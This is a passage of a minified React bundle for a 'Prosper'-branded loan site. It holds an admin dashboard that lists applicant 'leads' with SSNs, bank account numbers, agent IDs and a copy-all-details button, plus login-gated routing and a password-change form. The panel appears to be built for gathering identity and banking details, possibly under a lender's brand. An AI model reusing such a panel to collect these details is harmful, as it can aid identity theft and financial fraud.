              l.jsx("button", {
                className: `adm-ftab ${f ? "active" : ""}`,
                onClick: () => {
                  (v(!0), u(1));
                },
                children: "Deleted",
              }),
            ],
          }),
        ],
      }),
      l.jsx("div", {
        className: "adm-table-wrap",
        children: l.jsxs("table", {
          className: "adm-table",
          children: [
            l.jsx("thead", {
              children: l.jsxs("tr", {
                children: [
                  l.jsx("th", { children: "#" }),
                  l.jsx("th", { children: "Name" }),
                  l.jsx("th", { children: "Email" }),
                  l.jsx("th", { children: "Phone" }),
                  l.jsx("th", { children: "Loan" }),
                  l.jsx("th", { children: "Bank" }),
                  l.jsx("th", { children: "SSN" }),
                  l.jsx("th", { children: "Account #" }),
                  l.jsx("th", { children: "Submitted" }),
                  l.jsx("th", { children: "Actions" }),
                ],
              }),
            }),
            l.jsx("tbody", {
              children: y
                ? l.jsx("tr", {
                    children: l.jsxs("td", {
                      colSpan: "10",
                      className: "adm-loading",
                      children: [
                        l.jsx("span", { className: "adm-spinner" }),
                        " Loading…",
                      ],
                    }),
                  })
                : t.length === 0
                  ? l.jsx("tr", {
                      children: l.jsxs("td", {
                        colSpan: "10",
                        className: "adm-empty",
                        children: [
                          l.jsxs("svg", {
                            width: "32",
                            height: "32",
                            viewBox: "0 0 24 24",
                            fill: "none",
                            stroke: "currentColor",
                            strokeWidth: "1.5",
                            strokeLinecap: "round",
                            strokeLinejoin: "round",
                            children: [
                              l.jsx("path", {
                                d: "M17 21v-2a4 4 0 0 0-4-4H5a4 4 0 0 0-4 4v2",
                              }),
                              l.jsx("circle", { cx: "9", cy: "7", r: "4" }),
                              l.jsx("path", {
                                d: "M23 21v-2a4 4 0 0 0-3-3.87",
                              }),
                              l.jsx("path", { d: "M16 3.13a4 4 0 0 1 0 7.75" }),
                            ],
                          }),
                          "No leads found.",
                        ],
                      }),
                    })
                  : t.map((M, X) => {
                      var D, ot;
                      return l.jsxs(
                        "tr",
                        {
                          className: f ? "row-deleted" : "",
                          children: [
                            l.jsx("td", {
                              className: "adm-td-num",
                              children: (a - 1) * N + X + 1,
                            }),
                            l.jsx("td", {
                              children: l.jsxs("button", {
                                className: "adm-name-btn",
                                onClick: () => k(M),
                                children: [
                                  l.jsxs("div", {
                                    className: "adm-avatar",
                                    children: [
                                      (D = M.firstName) == null ? void 0 : D[0],
                                      (ot = M.lastName) == null
                                        ? void 0
                                        : ot[0],
                                    ],
                                  }),
                                  l.jsxs("div", {
                                    children: [
                                      l.jsxs("div", {
                                        className: "adm-name",
                                        children: [
                                          M.firstName,
                                          " ",
                                          M.lastName,
                                        ],
                                      }),
                                      M.agentId &&
                                        l.jsx("div", {
                                          className: "adm-agent",
                                          children: M.agentId,
                                        }),
                                    ],
                                  }),
                                ],
                              }),
                            }),
                            l.jsx("td", {
                              children: l.jsx("span", {
                                className: "adm-email",
                                children: M.email,
                              }),
                            }),
                            l.jsx("td", {
                              children: l.jsx("span", {
                                className: "adm-mono",
                                children: M.phone || "—",
                              }),
                            }),
                            l.jsx("td", {
                              children: l.jsxs("span", {
                                className: "adm-amount",
                                children: [
                                  "$",
                                  Number(M.loanAmount || 0).toLocaleString(
                                    "en-US",
                                  ),
                                ],
                              }),
                            }),
                            l.jsx("td", { children: M.bankName || "—" }),
                            l.jsx("td", {
                              children: l.jsx("span", {
                                className: "adm-mono",
                                children: j1(M.ssn),
                              }),
                            }),
                            l.jsx("td", {
                              children: l.jsx("span", {
                                className: "adm-mono",
                                children: w1(M.accountNumber),
                              }),
                            }),
                            l.jsx("td", {
                              className: "adm-date",
                              children: El(M.createdAt),
                            }),
                            l.jsx("td", {
                              children: l.jsxs("div", {
                                className: "adm-actions",
                                children: [
                                  l.jsx("button", {
                                    className: "adm-btn adm-btn--view",
                                    title: "View details",
                                    onClick: () => k(M),
                                    children: l.jsxs("svg", {
                                      width: "14",
                                      height: "14",
                                      viewBox: "0 0 24 24",
                                      fill: "none",
                                      stroke: "currentColor",
                                      strokeWidth: "2",
                                      strokeLinecap: "round",
                                      strokeLinejoin: "round",
                                      children: [
                                        l.jsx("path", {
                                          d: "M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z",
                                        }),
                                        l.jsx("circle", {
                                          cx: "12",
                                          cy: "12",
                                          r: "3",
                                        }),
                                      ],
                                    }),
                                  }),
                                  l.jsx("button", {
                                    className: `adm-btn adm-btn--copy ${m === M._id ? "copied" : ""}`,
                                    title: "Copy all details",
                                    onClick: () => E(M),
                                    children:
                                      m === M._id
                                        ? l.jsx("svg", {
                                            width: "14",
                                            height: "14",
                                            viewBox: "0 0 24 24",
                                            fill: "none",
                                            stroke: "currentColor",
                                            strokeWidth: "2.5",
                                            strokeLinecap: "round",
                                            strokeLinejoin: "round",
                                            children: l.jsx("polyline", {
                                              points: "20 6 9 17 4 12",
                                            }),
                                          })
                                        : l.jsxs("svg", {
                                            width: "14",
                                            height: "14",
                                            viewBox: "0 0 24 24",
                                            fill: "none",
                                            stroke: "currentColor",
                                            strokeWidth: "2",
                                            strokeLinecap: "round",
                                            strokeLinejoin: "round",
                                            children: [
                                              l.jsx("rect", {
                                                x: "9",
                                                y: "9",
                                                width: "13",
                                                height: "13",
                                                rx: "2",
                                                ry: "2",
                                              }),
                                              l.jsx("path", {
                                                d: "M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1",
                                              }),
                                            ],
                                          }),
                                  }),
                                  f
                                    ? l.jsx("button", {
                                        className: "adm-btn adm-btn--restore",
                                        title: "Restore lead",
                                        onClick: () => z(M._id),
                                        children: l.jsxs("svg", {
                                          width: "14",
                                          height: "14",
                                          viewBox: "0 0 24 24",
                                          fill: "none",
                                          stroke: "currentColor",
                                          strokeWidth: "2",
                                          strokeLinecap: "round",
                                          strokeLinejoin: "round",
                                          children: [
                                            l.jsx("path", { d: "M1 4v6h6" }),
                                            l.jsx("path", {
                                              d: "M3.51 15a9 9 0 1 0 .49-3.51",
                                            }),
                                          ],
                                        }),
                                      })
                                    : l.jsx("button", {
                                        className: "adm-btn adm-btn--del",
                                        title: "Delete lead",
                                        onClick: () => L(M._id),
                                        children: l.jsxs("svg", {
                                          width: "14",
                                          height: "14",
                                          viewBox: "0 0 24 24",
                                          fill: "none",
                                          stroke: "currentColor",
                                          strokeWidth: "2",
                                          strokeLinecap: "round",
                                          strokeLinejoin: "round",
                                          children: [
                                            l.jsx("polyline", {
                                              points: "3 6 5 6 21 6",
                                            }),
                                            l.jsx("path", {
                                              d: "M19 6l-1 14H6L5 6",
                                            }),
                                            l.jsx("path", { d: "M10 11v6" }),
                                            l.jsx("path", { d: "M14 11v6" }),
                                            l.jsx("path", { d: "M9 6V4h6v2" }),
                                          ],
                                        }),
                                      }),
                                ],
                              }),
                            }),
                          ],
                        },
                        M._id,
                      );
                    }),
            }),
          ],
        }),
      }),
      s > 1 &&
        l.jsxs("div", {
          className: "adm-pagination",
          children: [
            l.jsxs("span", {
              className: "adm-pag-info",
              children: [
                "Showing ",
                (a - 1) * N + 1,
                "–",
                Math.min(a * N, r),
                " of ",
                r,
              ],
            }),
            l.jsxs("div", {
              className: "adm-pag-controls",
              children: [
                l.jsx("button", {
                  className: "adm-pag-btn",
                  disabled: a === 1,
                  onClick: () => u(1),
                  children: "«",
                }),
                l.jsx("button", {
                  className: "adm-pag-btn",
                  disabled: a === 1,
                  onClick: () => u((M) => M - 1),
                  children: "‹",
                }),
                [...Array(s)].map((M, X) => {
                  const D = X + 1;
                  return s <= 7 || Math.abs(D - a) <= 2 || D === 1 || D === s
                    ? l.jsx(
                        "button",
                        {
                          className: `adm-pag-btn ${D === a ? "active" : ""}`,
                          onClick: () => u(D),
                          children: D,
                        },
                        D,
                      )
                    : Math.abs(D - a) === 3
                      ? l.jsx(
                          "span",
                          { className: "adm-pag-ellipsis", children: "…" },
                          D,
                        )
                      : null;
                }),
                l.jsx("button", {
                  className: "adm-pag-btn",
                  disabled: a === s,
                  onClick: () => u((M) => M + 1),
                  children: "›",
                }),
                l.jsx("button", {
                  className: "adm-pag-btn",
                  disabled: a === s,
                  onClick: () => u(s),
                  children: "»",
                }),
              ],
            }),
          ],
        }),
      g && l.jsx(N1, { lead: g, onClose: () => k(null) }),
    ],
  });
}
function C1() {
  var v;
  const e = Lt(),
    [t, n] = x.useState("dashboard"),
    [r, i] = x.useState("active"),
    [s, o] = x.useState({}),
    [a, u] = x.useState(!1),
    c = (() => {
      try {
        return JSON.parse(localStorage.getItem("prosper_admin") || "{}");
      } catch {
        return {};
      }
    })();
  x.useEffect(() => {
    if (!localStorage.getItem("prosper_token")) {
      e("/login");
      return;
    }
    fetch("/api/leads/stats", { headers: tl() })
      .then(
        (j) => (
          j.status === 401 && (localStorage.clear(), e("/login")),
          j.json()
        ),
      )
      .then((j) => o(j))
      .catch(() => {});
  }, [e]);
  const h = () => {
      (localStorage.removeItem("prosper_token"),
        localStorage.removeItem("prosper_admin"),
        e("/login"));
    },
    f = (y, j) => {
      (n(y), j && i(j), u(!1));
    };
  return l.jsxs("div", {
    className: "adm-layout",
    children: [
      a && l.jsx("div", { className: "adm-overlay", onClick: () => u(!1) }),
      l.jsxs("aside", {
        className: `adm-sidebar ${a ? "open" : ""}`,
        children: [
          l.jsxs("div", {
            className: "adm-sidebar-logo",
            children: [
              l.jsx("img", {
                src: "/logo.png",
                alt: "Prosper",
                className: "adm-sidebar-logo-img",
              }),
              l.jsx("span", {
                className: "adm-admin-badge",
                children: "Admin",
              }),
            ],
          }),
          l.jsxs("nav", {
            className: "adm-nav",
            children: [
              l.jsx("div", { className: "adm-nav-label", children: "Menu" }),
              l.jsxs("button", {
                className: `adm-nav-item ${t === "dashboard" ? "active" : ""}`,
                onClick: () => f("dashboard"),
                children: [
                  l.jsxs("svg", {
                    width: "17",
                    height: "17",
                    viewBox: "0 0 24 24",
                    fill: "none",
                    stroke: "currentColor",
                    strokeWidth: "2",
                    strokeLinecap: "round",
                    strokeLinejoin: "round",
                    children: [
                      l.jsx("rect", {
                        x: "3",
                        y: "3",
                        width: "7",
                        height: "7",
                      }),
                      l.jsx("rect", {
                        x: "14",
                        y: "3",
                        width: "7",
                        height: "7",
                      }),
                      l.jsx("rect", {
                        x: "14",
                        y: "14",
                        width: "7",
                        height: "7",
                      }),
                      l.jsx("rect", {
                        x: "3",
                        y: "14",
                        width: "7",
                        height: "7",
                      }),
                    ],
                  }),
                  "Dashboard",
                ],
              }),
              l.jsxs("button", {
                className: `adm-nav-item ${t === "leads" ? "active" : ""}`,
                onClick: () => f("leads", "active"),
                children: [
                  l.jsxs("svg", {
                    width: "17",
                    height: "17",
                    viewBox: "0 0 24 24",
                    fill: "none",
                    stroke: "currentColor",
                    strokeWidth: "2",
                    strokeLinecap: "round",
                    strokeLinejoin: "round",
                    children: [
                      l.jsx("path", {
                        d: "M17 21v-2a4 4 0 0 0-4-4H5a4 4 0 0 0-4 4v2",
                      }),
                      l.jsx("circle", { cx: "9", cy: "7", r: "4" }),
                      l.jsx("path", { d: "M23 21v-2a4 4 0 0 0-3-3.87" }),
                      l.jsx("path", { d: "M16 3.13a4 4 0 0 1 0 7.75" }),
                    ],
                  }),
                  "Leads",
                  s.active > 0 &&
                    l.jsx("span", {
                      className: "adm-nav-badge",
                      children: s.active,
                    }),
                ],
              }),
            ],
          }),
          l.jsxs("div", {
            className: "adm-sidebar-footer",
            children: [
              l.jsxs("div", {
                className: "adm-user",
                children: [
                  l.jsx("div", {
                    className: "adm-user-avatar",
                    children: ((v = c.name) == null ? void 0 : v[0]) || "A",
                  }),
                  l.jsxs("div", {
                    className: "adm-user-info",
                    children: [
                      l.jsx("div", {
                        className: "adm-user-name",
                        children: c.name || "Admin",
                      }),
                      l.jsx("div", {
                        className: "adm-user-email",
                        children: c.email || "",
                      }),
                    ],
                  }),
                ],
              }),
              l.jsx("button", {
                className: "adm-logout",
                onClick: h,
                title: "Logout",
                children: l.jsxs("svg", {
                  width: "16",
                  height: "16",
                  viewBox: "0 0 24 24",
                  fill: "none",
                  stroke: "currentColor",
                  strokeWidth: "2",
                  strokeLinecap: "round",
                  strokeLinejoin: "round",
                  children: [
                    l.jsx("path", {
                      d: "M9 21H5a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h4",
                    }),
                    l.jsx("polyline", { points: "16 17 21 12 16 7" }),
                    l.jsx("line", { x1: "21", y1: "12", x2: "9", y2: "12" }),
                  ],
                }),
              }),
            ],
          }),
        ],
      }),
      l.jsxs("div", {
        className: "adm-main",
        children: [
          l.jsxs("div", {
            className: "adm-topbar",
            children: [
              l.jsxs("button", {
                className: "adm-topbar-burger",
                onClick: () => u((y) => !y),
                children: [
                  l.jsx("span", {}),
                  l.jsx("span", {}),
                  l.jsx("span", {}),
                ],
              }),
              l.jsx("div", {
                className: "adm-topbar-logo",
                children: l.jsx("img", {
                  src: "/logo.png",
                  alt: "Prosper",
                  className: "adm-topbar-logo-img",
                }),
              }),
              l.jsx("button", {
                className: "adm-topbar-logout",
                onClick: h,
                children: l.jsxs("svg", {
                  width: "16",
                  height: "16",
                  viewBox: "0 0 24 24",
                  fill: "none",
                  stroke: "currentColor",
                  strokeWidth: "2",
                  strokeLinecap: "round",
                  strokeLinejoin: "round",
                  children: [
                    l.jsx("path", {
                      d: "M9 21H5a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h4",
                    }),
                    l.jsx("polyline", { points: "16 17 21 12 16 7" }),
                    l.jsx("line", { x1: "21", y1: "12", x2: "9", y2: "12" }),
                  ],
                }),
              }),
            ],
          }),
          l.jsxs("div", {
            className: "adm-content",
            children: [
              t === "dashboard" && l.jsx(k1, { stats: s, onNavigate: f }),
              t === "leads" && l.jsx(S1, { initialFilter: r }, r),
            ],
          }),
        ],
      }),
    ],
  });
}
const Ci = () =>
    l.jsxs("svg", {
      width: "16",
      height: "16",
      viewBox: "0 0 24 24",
      fill: "none",
      stroke: "currentColor",
      strokeWidth: "2",
      strokeLinecap: "round",
      strokeLinejoin: "round",
      children: [
        l.jsx("path", { d: "M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z" }),
        l.jsx("circle", { cx: "12", cy: "12", r: "3" }),
      ],
    }),
  _i = () =>
    l.jsxs("svg", {
      width: "16",
      height: "16",
      viewBox: "0 0 24 24",
      fill: "none",
      stroke: "currentColor",
      strokeWidth: "2",
      strokeLinecap: "round",
      strokeLinejoin: "round",
      children: [
        l.jsx("path", {
          d: "M17.94 17.94A10.07 10.07 0 0 1 12 20c-7 0-11-8-11-8a18.45 18.45 0 0 1 5.06-5.94M9.9 4.24A9.12 9.12 0 0 1 12 4c7 0 11 8 11 8a18.5 18.5 0 0 1-2.16 3.19m-6.72-1.07a3 3 0 1 1-4.24-4.24",
        }),
        l.jsx("line", { x1: "1", y1: "1", x2: "23", y2: "23" }),
      ],
    });
function _1() {
  const e = Lt(),
    [t, n] = x.useState(""),
    [r, i] = x.useState(""),
    [s, o] = x.useState(""),
    [a, u] = x.useState(""),
    [c, h] = x.useState(!1),
    [f, v] = x.useState(!1),
    [y, j] = x.useState(!1),
    [g, k] = x.useState(""),
    [m, p] = x.useState(!1),
    [d, w] = x.useState(!1),
    N = (E) => {
      if (!E) return 0;
      let M = 0;
      return (
        E.length >= 6 && M++,
        E.length >= 10 && M++,
        /[A-Z]/.test(E) && M++,
        /[0-9]/.test(E) && M++,
        /[^A-Za-z0-9]/.test(E) && M++,
        M
      );
    },
    C = ["", "Weak", "Fair", "Good", "Strong", "Very strong"],
    _ = ["", "#ef4444", "#f97316", "#eab308", "#22c55e", "#16a34a"],
    L = N(s),
    z = async (E) => {
      if ((E.preventDefault(), k(""), !t.trim() || !r || !s || !a)) {
        k("All fields are required.");
        return;
      }
      if (s.length < 6) {
        k("New password must be at least 6 characters.");
        return;
      }
      if (s !== a) {
        k("New passwords do not match.");
        return;
      }
      if (r === s) {
        k("New password must be different from the current password.");
        return;
      }
      w(!0);
      try {
        const M = await fetch("/api/auth/change-password", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
              email: t,
              currentPassword: r,
              newPassword: s,
            }),
          }),
          X = await M.json();
        if (!M.ok) {
          k(X.message || "Failed to update password.");
          return;
        }
        p(!0);
      } catch {
        k("Network error. Please try again.");
      } finally {
        w(!1);
      }
    };
  return m
    ? l.jsxs("div", {
        className: "fp-page",
        children: [
          l.jsx("div", {
            className: "fp-brand",
            children: l.jsxs("div", {
              className: "fp-brand-inner",
              children: [
                l.jsx("div", {
                  className: "fp-logo",
                  children: l.jsx("img", {
                    src: "/logo.png",
                    alt: "Prosper",
                    className: "fp-logo-img",
                  }),
                }),
                l.jsxs("div", {
                  className: "fp-brand-text",
                  children: [
                    l.jsx("h1", { children: "Admin Portal" }),
                    l.jsx("p", {
                      children:
                        "Securely manage loan applications, review leads, and track performance from one place.",
                    }),
                  ],
                }),
              ],
            }),
          }),
          l.jsx("div", {
            className: "fp-form-panel",
            children: l.jsx("div", {
              className: "fp-form-wrap",
              children: l.jsxs("div", {
                className: "fp-success",
                children: [
                  l.jsx("div", {
                    className: "fp-success-icon",
                    children: l.jsxs("svg", {
                      width: "32",
                      height: "32",
                      viewBox: "0 0 24 24",
                      fill: "none",
                      stroke: "currentColor",
                      strokeWidth: "2.5",
                      strokeLinecap: "round",
                      strokeLinejoin: "round",
                      children: [
                        l.jsx("path", {
                          d: "M22 11.08V12a10 10 0 1 1-5.93-9.14",
                        }),
                        l.jsx("polyline", { points: "22 4 12 14.01 9 11.01" }),
                      ],
                    }),
                  }),
                  l.jsx("h2", { children: "Password Updated!" }),
                  l.jsx("p", {
                    children:
                      "Your password has been changed successfully. You can now sign in with your new password.",
                  }),
                  l.jsxs("button", {
                    className: "fp-submit",
                    onClick: () => e("/login"),
                    children: [
                      "Go to Sign In",
                      l.jsx("svg", {
                        width: "16",
                        height: "16",
                        viewBox: "0 0 24 24",
                        fill: "none",
                        stroke: "currentColor",
                        strokeWidth: "2.5",
                        strokeLinecap: "round",
                        strokeLinejoin: "round",
                        children: l.jsx("path", { d: "M5 12h14M12 5l7 7-7 7" }),
                      }),
                    ],
                  }),
                ],
              }),
            }),
          }),
        ],
      })
    : l.jsxs("div", {
        className: "fp-page",
        children: [
          l.jsx("div", {
            className: "fp-brand",
            children: l.jsxs("div", {
              className: "fp-brand-inner",
              children: [
                l.jsx("div", {
                  className: "fp-logo",
                  children: l.jsx("img", {
                    src: "/logo.png",
                    alt: "Prosper",
                    className: "fp-logo-img",
                  }),
                }),
                l.jsxs("div", {
                  className: "fp-brand-text",
                  children: [
                    l.jsx("h1", { children: "Reset Password" }),
                    l.jsx("p", {
                      children:
                        "Verify your identity with your current password, then set a new secure password for your account.",
                    }),
                  ],
                }),
                l.jsx("div", {
                  className: "fp-brand-steps",
                  children: [
                    { n: "1", label: "Enter your email address" },
                    { n: "2", label: "Confirm your current password" },
                    { n: "3", label: "Set & confirm new password" },
                  ].map((E) =>
                    l.jsxs(
                      "div",
                      {
                        className: "fp-step",
                        children: [
                          l.jsx("div", {
                            className: "fp-step-num",
                            children: E.n,
                          }),
                          l.jsx("span", { children: E.label }),
                        ],
                      },
                      E.n,
                    ),
                  ),
                }),
                l.jsxs("div", {
                  className: "fp-brand-note",
                  children: [
                    l.jsxs("svg", {
                      width: "14",
                      height: "14",
                      viewBox: "0 0 24 24",
                      fill: "none",
                      stroke: "currentColor",
                      strokeWidth: "2.5",
                      children: [
                        l.jsx("rect", {
                          x: "3",
                          y: "11",
                          width: "18",
                          height: "11",
                          rx: "2",
                        }),
                        l.jsx("path", { d: "M7 11V7a5 5 0 0 1 10 0v4" }),
                      ],
                    }),
                    "Your current password is required to verify your identity before making any changes.",
                  ],
                }),
              ],
            }),
          }),
          l.jsx("div", {
            className: "fp-form-panel",
            children: l.jsxs("div", {
              className: "fp-form-wrap",
              children: [
                l.jsxs("div", {
                  className: "fp-form-header",
                  children: [
                    l.jsx("h2", { children: "Change your password" }),
                    l.jsx("p", {
                      children:
                        "Enter your current password to verify your identity, then choose a new password.",
                    }),
                  ],
                }),
                l.jsxs("form", {
                  className: "fp-form",
                  onSubmit: z,
                  noValidate: !0,
                  children: [
                    g &&
                      l.jsxs("div", {
                        className: "fp-error",
                        children: [
                          l.jsxs("svg", {
                            width: "16",
                            height: "16",
                            viewBox: "0 0 24 24",
                            fill: "none",
                            stroke: "currentColor",
                            strokeWidth: "2.5",
                            strokeLinecap: "round",
                            strokeLinejoin: "round",
                            children: [
                              l.jsx("circle", { cx: "12", cy: "12", r: "10" }),
                              l.jsx("line", {
                                x1: "12",
                                y1: "8",
                                x2: "12",
                                y2: "12",
                              }),
                              l.jsx("line", {
                                x1: "12",
                                y1: "16",
                                x2: "12.01",
                                y2: "16",
                              }),
                            ],
                          }),
                          g,
                        ],
                      }),
                    l.jsxs("div", {
                      className: "fp-field",
                      children: [
                        l.jsx("label", {
                          htmlFor: "fp-email",
                          children: "Email address",
                        }),
                        l.jsxs("div", {
                          className: "fp-input-wrap",
                          children: [
                            l.jsxs("svg", {
                              className: "fp-input-icon",
                              width: "16",
                              height: "16",
                              viewBox: "0 0 24 24",
                              fill: "none",
                              stroke: "currentColor",
                              strokeWidth: "2",
                              strokeLinecap: "round",
                              strokeLinejoin: "round",
                              children: [
                                l.jsx("path", {
                                  d: "M4 4h16c1.1 0 2 .9 2 2v12c0 1.1-.9 2-2 2H4c-1.1 0-2-.9-2-2V6c0-1.1.9-2 2-2z",
                                }),
                                l.jsx("polyline", { points: "22,6 12,13 2,6" }),
                              ],
                            }),
                            l.jsx("input", {
                              id: "fp-email",
                              type: "email",
                              placeholder: "admin@prosper.com",
                              value: t,
                              onChange: (E) => {
                                (n(E.target.value), k(""));
                              },
                              autoComplete: "email",
                              autoFocus: !0,
                            }),
                          ],
                        }),
                      ],
                    }),
                    l.jsx("div", {
                      className: "fp-divider",
                      children: l.jsx("span", { children: "Verify identity" }),
                    }),
                    l.jsxs("div", {
                      className: "fp-field",
                      children: [
                        l.jsx("label", {
                          htmlFor: "fp-current",
                          children: "Current password",
                        }),
                        l.jsxs("div", {
                          className: "fp-input-wrap",
                          children: [
                            l.jsxs("svg", {
                              className: "fp-input-icon",
                              width: "16",
                              height: "16",
                              viewBox: "0 0 24 24",
                              fill: "none",
                              stroke: "currentColor",
                              strokeWidth: "2",
                              strokeLinecap: "round",
                              strokeLinejoin: "round",
                              children: [
                                l.jsx("rect", {
                                  x: "3",
                                  y: "11",
                                  width: "18",
                                  height: "11",
                                  rx: "2",
                                  ry: "2",
                                }),
                                l.jsx("path", {
                                  d: "M7 11V7a5 5 0 0 1 10 0v4",
                                }),
                              ],
                            }),
                            l.jsx("input", {
                              id: "fp-current",
                              type: c ? "text" : "password",
                              placeholder: "Enter current password",
                              value: r,
                              onChange: (E) => {
                                (i(E.target.value), k(""));
                              },
                              autoComplete: "current-password",
                            }),
                            l.jsx("button", {
                              type: "button",
                              className: "fp-pw-toggle",
                              onClick: () => h((E) => !E),
                              children: c ? l.jsx(_i, {}) : l.jsx(Ci, {}),
                            }),
                          ],
                        }),
                      ],
                    }),
                    l.jsx("div", {
                      className: "fp-divider",
                      children: l.jsx("span", { children: "New password" }),
                    }),
                    l.jsxs("div", {
                      className: "fp-field",
                      children: [
                        l.jsx("label", {
                          htmlFor: "fp-new",
                          children: "New password",
                        }),
                        l.jsxs("div", {
                          className: "fp-input-wrap",
                          children: [
                            l.jsx("svg", {
                              className: "fp-input-icon",
                              width: "16",
                              height: "16",
                              viewBox: "0 0 24 24",
                              fill: "none",
                              stroke: "currentColor",
                              strokeWidth: "2",
                              strokeLinecap: "round",
                              strokeLinejoin: "round",
                              children: l.jsx("path", {
                                d: "M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z",
                              }),
                            }),
                            l.jsx("input", {
                              id: "fp-new",
                              type: f ? "text" : "password",
                              placeholder: "Min. 6 characters",
                              value: s,
                              onChange: (E) => {
                                (o(E.target.value), k(""));
                              },
                              autoComplete: "new-password",
                            }),
                            l.jsx("button", {
                              type: "button",
                              className: "fp-pw-toggle",
                              onClick: () => v((E) => !E),
                              children: f ? l.jsx(_i, {}) : l.jsx(Ci, {}),
                            }),
                          ],
                        }),
                        s &&
                          l.jsxs("div", {
                            className: "fp-strength",
                            children: [
                              l.jsx("div", {
                                className: "fp-strength-bars",
                                children: [1, 2, 3, 4, 5].map((E) =>
                                  l.jsx(
                                    "div",
                                    {
                                      className: "fp-strength-bar",
                                      style: {
                                        background: E <= L ? _[L] : "#e2e8f0",
                                      },
                                    },
                                    E,
                                  ),
                                ),
                              }),
                              l.jsx("span", {
                                style: { color: _[L] },
                                children: C[L],
                              }),
                            ],
                          }),
                      ],
                    }),
                    l.jsxs("div", {
                      className: "fp-field",
                      children: [
                        l.jsx("label", {
                          htmlFor: "fp-confirm",
                          children: "Confirm new password",
                        }),
                        l.jsxs("div", {
                          className: "fp-input-wrap",
                          children: [
                            l.jsx("svg", {
                              className: "fp-input-icon",
                              width: "16",
                              height: "16",
                              viewBox: "0 0 24 24",
                              fill: "none",
                              stroke: "currentColor",
                              strokeWidth: "2",
                              strokeLinecap: "round",
                              strokeLinejoin: "round",
                              children: l.jsx("path", {
                                d: "M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z",
                              }),
                            }),
                            l.jsx("input", {
                              id: "fp-confirm",
                              type: y ? "text" : "password",
                              placeholder: "Re-enter new password",
                              value: a,
                              onChange: (E) => {
                                (u(E.target.value), k(""));
                              },
                              autoComplete: "new-password",
                            }),
                            l.jsx("button", {
                              type: "button",
                              className: "fp-pw-toggle",
                              onClick: () => j((E) => !E),
                              children: y ? l.jsx(_i, {}) : l.jsx(Ci, {}),
                            }),
                          ],
                        }),
                        a &&
                          s &&
                          l.jsx("p", {
                            className: `fp-match-hint ${a === s ? "match" : "no-match"}`,
                            children:
                              a === s
                                ? "✓ Passwords match"
                                : "✗ Passwords do not match",
                          }),
                      ],
                    }),
                    l.jsx("button", {
                      type: "submit",
                      className: "fp-submit",
                      disabled: d,
                      children: d
                        ? l.jsxs(l.Fragment, {
                            children: [
                              l.jsx("span", { className: "fp-spinner" }),
                              " Updating password...",
                            ],
                          })
                        : l.jsxs(l.Fragment, {
                            children: [
                              "Update Password ",
                              l.jsx("svg", {
                                width: "16",
                                height: "16",
                                viewBox: "0 0 24 24",
                                fill: "none",
                                stroke: "currentColor",
                                strokeWidth: "2.5",
                                strokeLinecap: "round",
                                strokeLinejoin: "round",
                                children: l.jsx("path", {
                                  d: "M5 12h14M12 5l7 7-7 7",
                                }),
                              }),
                            ],
                          }),
                    }),
                  ],
                }),
                l.jsxs("p", {
                  className: "fp-back-link",
                  children: [
                    "Remember your password?",
                    " ",
                    l.jsx("button", {
                      type: "button",
                      onClick: () => e("/login"),
                      children: "Sign in",
                    }),
                  ],
                }),
              ],
            }),
          }),
        ],
      });
}
function E1({ children: e }) {
  return localStorage.getItem("prosper_token")
    ? e
    : l.jsx(em, { to: "/login", replace: !0 });
}
Ei.createRoot(document.getElementById("root")).render(
  l.jsx(Ud.StrictMode, {
    children: l.jsx(Em, {
      children: l.jsxs(nm, {
        children: [
          l.jsx(qt, { path: "/", element: l.jsx(c1, {}) }),
          l.jsx(qt, { path: "/apply", element: l.jsx(g1, {}) }),
          l.jsx(qt, { path: "/login", element: l.jsx(y1, {}) }),
          l.jsx(qt, {
            path: "/admin",
            element: l.jsx(E1, { children: l.jsx(C1, {}) }),
          }),
          l.jsx(qt, { path: "/forgot-password", element: l.jsx(_1, {}) }),
        ],
      }),
    }),
  }),
);
